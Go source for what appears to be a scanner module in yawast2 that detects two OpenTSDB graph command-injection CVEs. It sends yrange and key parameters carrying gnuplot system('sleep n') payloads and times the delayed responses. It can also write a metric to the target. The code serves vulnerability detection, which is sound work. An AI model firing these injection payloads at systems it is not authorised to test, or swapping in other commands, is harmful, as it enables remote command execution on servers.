package apps

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(OpenTSDB{}) }

const (
	ruleOpenTSDBYRange = "app.opentsdb.cve-2020-35476"
	ruleOpenTSDBKey    = "app.opentsdb.cve-2023-25826"
)

// openTSDBParams are the graph parameters that reach gnuplot's script, and
// what each holds to run sleep(n): yrange (CVE-2020-35476, through 2.4.0)
// takes a gnuplot expression, whose system() runs a shell; key
// (CVE-2023-25826, through 2.4.1, the first fix's gap) ends its line with
// a semicolon and starts gnuplot's system command.
var openTSDBParams = []struct {
	rule, param string
	value       func(secs int) string
	extra       url.Values
}{
	{ruleOpenTSDBYRange, "yrange", func(s int) string { return fmt.Sprintf("[0:system('sleep %d')]", s) },
		url.Values{"xrange": {"10:10"}, "ylabel": {""}}},
	{ruleOpenTSDBKey, "key", func(s int) string { return fmt.Sprintf(`;system "sleep %d" "`, s) },
		url.Values{"ylabel": {"1"}, "y2range": {"[42:42]"}}},
}

// OpenTSDB checks OpenTSDB (no authentication as it ships) for two command
// injections in its graphs (/q), which write the request's parameters
// into a gnuplot script and run it: CVE-2020-35476 (yrange, through 2.4.0)
// and CVE-2023-25826 (key, through 2.4.1, the latest release). Anyone runs
// commands on the server.
//
// On OpenTSDB (/api/version), it takes a metric from /api/suggest and asks
// for its graph with each parameter running sleep(n): the answer delayed
// as asked (inject.ConfirmDelay: a 0 control, the delay doubled) means
// the shell ran it. Every request carries a random parameter of its own,
// so OpenTSDB's graph cache doesn't answer it. With no metric, at
// --level intrusive it stores one data point under a metric named
// yawast.<random> first (OpenTSDB creates metrics on write as it ships).
type OpenTSDB struct{}

func (OpenTSDB) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.opentsdb",
		Name: "OpenTSDB graph command injection (CVE-2020-35476, CVE-2023-25826)",
		Description: "On OpenTSDB, asks a metric's graph with yrange and then key running sleep(n) through gnuplot: the " +
			"answer delayed as asked (confirmed with controls and the delay doubled) means anyone runs commands.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Escalates: []engine.Escalation{{Level: engine.Intrusive, Adds: "On an OpenTSDB with no metric, stores one data " +
			"point under a metric named yawast.<random> to graph (it stays)."}},
		Tags:  []string{"apps", "opentsdb", "java", "rce", "injection"},
		Rules: []string{ruleOpenTSDBYRange, ruleOpenTSDBKey},
	}
}

func (OpenTSDB) Run(ctx context.Context, env *engine.Env) error {
	ver, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/api/version"}).String())
	if err != nil || ver.Response.StatusCode != http.StatusOK {
		return nil
	}
	var v struct {
		Version string `json:"version"`
		Status  string `json:"repo_status"`
	}
	if json.Unmarshal(ver.Body, &v) != nil || v.Version == "" || v.Status == "" {
		return nil // not OpenTSDB
	}
	metric := openTSDBMetric(ctx, env)
	if metric == "" {
		return nil
	}
	graph := env.Target.ResolveReference(&url.URL{Path: "/q"}).String()
	for _, p := range openTSDBParams {
		if err := ctx.Err(); err != nil {
			return err
		}
		var last *httpx.Exchange
		var lastURL string
		res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
			q := url.Values{"start": {"2000/01/01-00:00:00"}, "m": {"sum:" + metric}, "o": {""}, "wxh": {"640x480"},
				"style": {"linespoint"}, "grid": {"t"}, "json": {""}, "yw": {strings.ToLower(inject.Letters(10))},
				p.param: {p.value(secs)}}
			for k, vs := range p.extra {
				q[k] = vs
			}
			u := graph + "?" + q.Encode()
			ex, err := env.HTTP.Get(ctx, u)
			if err != nil {
				return 0, err
			}
			last, lastURL = ex, u
			return ex.Duration, nil
		})
		if err != nil || !ok || last == nil {
			continue
		}
		ev := last.Evidence()
		ev.Payload = p.param + "=" + p.value(res.Seconds)
		ev.Data = map[string]string{"version": v.Version, "metric": metric, "timings": fmt.Sprint(res.Observed),
			"shown": fmt.Sprintf("the graph's %s parameter running sleep(n) through gnuplot delayed the answer as asked "+
				"(%v, with controls and the delay doubled): the shell ran it", p.param, res.Observed)}
		env.Emit(finding.Finding{RuleID: p.rule, Confidence: finding.ConfidenceFirm,
			Location: finding.Location{URL: lastURL, Method: http.MethodGet, Parameter: p.param, ParameterIn: "query"},
			Evidence: ev})
	}
	return nil
}

// openTSDBMetric is a metric to graph: the first /api/suggest lists, or,
// at --level intrusive with none, one it stores a data point under.
func openTSDBMetric(ctx context.Context, env *engine.Env) string {
	sug, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/api/suggest", RawQuery: "type=metrics&q=&max=10"}).String())
	if err == nil && sug.Response.StatusCode == http.StatusOK {
		var metrics []string
		if json.Unmarshal(sug.Body, &metrics) == nil && len(metrics) > 0 {
			return metrics[0]
		}
	}
	if !env.Allows(engine.Intrusive) {
		return ""
	}
	metric := "yawast." + strings.ToLower(inject.Letters(10))
	body, _ := json.Marshal(map[string]any{"metric": metric, "timestamp": time.Now().Unix(), "value": 1,
		"tags": map[string]string{"source": "yawast"}})
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, env.Target.ResolveReference(&url.URL{Path: "/api/put"}).String(),
		bytes.NewReader(body))
	if err != nil {
		return ""
	}
	req.Header.Set("Content-Type", "application/json")
	put, err := env.HTTP.Do(req)
	if err != nil || put.Response.StatusCode >= 300 {
		return ""
	}
	// The point is graphed only once a query finds it (HBase writes
	// behind): ask for it, a few seconds at most.
	query := env.Target.ResolveReference(&url.URL{Path: "/api/query", RawQuery: url.Values{"start": {"1h-ago"},
		"m": {"sum:" + metric}}.Encode()}).String()
	for range 10 {
		if q, err := env.HTTP.Get(ctx, query); err == nil && q.Response.StatusCode == http.StatusOK && bytes.Contains(q.Body, []byte(`"dps":{"`)) {
			return metric
		}
		select {
		case <-ctx.Done():
			return ""
		case <-time.After(time.Second):
		}
	}
	return metric
}
